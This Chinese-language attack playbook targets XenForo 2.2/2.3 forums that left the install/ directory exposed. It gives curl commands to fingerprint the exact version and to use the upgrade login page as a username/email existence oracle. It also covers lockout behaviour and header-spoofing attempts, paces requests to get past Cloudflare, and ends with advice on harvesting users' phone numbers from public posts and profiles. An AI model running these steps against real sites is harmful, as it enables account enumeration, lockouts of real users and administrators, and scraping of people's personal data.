## 适用
XenForo 2.2/2.3，站点安装完成后未删除 `install/` 目录，且（可能）通过 Cloudflare/反代暴露。
前置：无需账号；请求带浏览器 UA；目标有 Cloudflare 时保持 ≥3s/请求。

## 1. 指纹与版本（1-2 包）
```bash
curl -k -sS -i https://TARGET/et/install/          # 303 -> /et/install/index.php?upgrade/
curl -k -sS https://TARGET/et/install/index.php?upgrade/ | grep -E 'Upgrade system login|p-footer-version'
# title=Upgrade system login | XenForo ; <span class="p-footer-version">v2.3.13</span>
```
判据：正常站点应为 404 或站点首页；出现「Upgrade system login | XenForo」即安装目录未删除，页脚 `p-footer-version` 给出精确版本。
注意：安装路径不一定是 `/install/`，先按站点根/子目录（本例 `/et/`）拼；Cloudflare 前置时 `/et/src/config.php` 403、`/et/.env` 与 `/et/.git/HEAD` 会被 WAF 403 拦，属正常，不代表路径不存在。

## 2. 用户名/邮箱存在性 oracle（每名 1 次，<5 次不锁）
```bash
# 先取页面里的 _xfToken，与会话 cookie 一起用
curl -k -sS -c jar -b jar 'https://TARGET/et/install/index.php?upgrade/' | grep -oE 'name="_xfToken" value="[^"]+"'
# 存在用户
curl -k -sS -c jar -b jar -X POST 'https://TARGET/et/install/index.php?upgrade/login' \
  --data 'login=Baron&password=Wrong_1!&_xfToken=TOKEN'
#   -> "Incorrect password. Please try again."        （本例 4939B）
# 不存在用户
curl -k -sS -c jar -b jar -X POST 'https://TARGET/et/install/index.php?upgrade/login' \
  --data 'login=zzq_rand_9931&password=Wrong_1!&_xfToken=TOKEN'
#   -> "The requested user 'zzq_rand_9931' could not be found."   （本例 4963B）
```
判据：两条报文字符串不同即 oracle 成立；正常 `/et/login/` 的失败文案是泛化的，本入口绕过了该保护。
邮箱：登录框标签是 "Name or email"，接口结构上应接受邮箱，但**本次未单独实测邮箱字符串**，需要时先用一个已知邮箱做正负对照再批量。
可靠性：先用已知存在的账号（从 `/et/members/?key=staff_members`、帖子作者、members 列表取得）做一次正向对照，再用随机名做负向对照，两者都符合预期再批量。
_xfToken 每个会话重新取；token 过期会返回登录页而非常规报错，别误判为「用户不存在」。

## 3. 锁定机制（实测）
- 同一规范化用户名第 5 次失败：`Your account has temporarily been locked due to failed login attempts.`
- 大写变体同样命中 → 按账号（大小写不敏感）计数，换全新 cookie 会话仍 locked。
- `X-Forwarded-For` / `X-Real-IP` / `Forwarded: for=` 伪造对已锁名无效（仍 locked）；`CF-Connecting-IP` 在 Cloudflare 下直接 `error code: 1000`。
- 因此：无多出口 IP 时口令攻击 = 5 次/窗口/账号，且锁定会波及真实用户登录（含管理员），慎用；枚举阶段每个名字只打 1 次。

## 4. install 向导与 install-lock（重装路线的负结论）
```bash
curl -k -sS 'https://TARGET/et/install/index.php?install/'
# 200: "You have already completed installation. If you wish to reinstall, please delete the file internal_data/install-lock.php."
curl -k -sS 'https://TARGET/et/install/index.php?install/step/1'   # 同为「已安装」提示
```
- 锁在 = 不能重装；页面虽回显锁文件路径，但没有文件删除/写入原语就无法移除。
- `?upgrade/run` 返回同一登录页（200），`?upgrade/step|check`、`?requirements|db` 均 404（本例 4940B）→ 无未认证 upgrade 执行面。
- 结论：该暴露是「版本泄露 + 账号枚举 + 账号锁定」的使能型信息泄露，不是 RCE / 文件写入 / 数据库访问。

## 5. 坑
- 每次失败都会计入该用户名的锁定计数；枚举不同名字时每个名字只试 1 次，避免把目标账号（尤其管理员）锁死。
- 用 CF-Connecting-IP 伪造会被 Cloudflare 拒（error 1000），不要把它当绕过手段。
- 版本较新时别硬套老 CVE：2.3.13 上 2.3 相关 XSS/OAuth/开放重定向 CVE 均不适用。
- 站点可能部署在子路径（本例 `/et/`），把 `TARGET` 换成 `https://host/<子目录>`，不要再重复拼一层。

## 6. 结论口径 / 数据面核查
该缺陷 = 精确版本泄露 + 全站用户名/邮箱存在性枚举 + 按账号临时锁定 DoS；未认证拿不到执行面，也无法转成服务器会话/凭据/数据库访问。
若任务目标是电话/用户资料等业务数据：先 `GET /et/register/` 看表单字段——XenForo 默认只有 Username/Email/Password/DOB/Location/Verification，**没有电话字段**；电话号码一般只出现在公开 UGC（帖子、资料页、profile posts），应回到那些可见面去收割，不要指望本入口。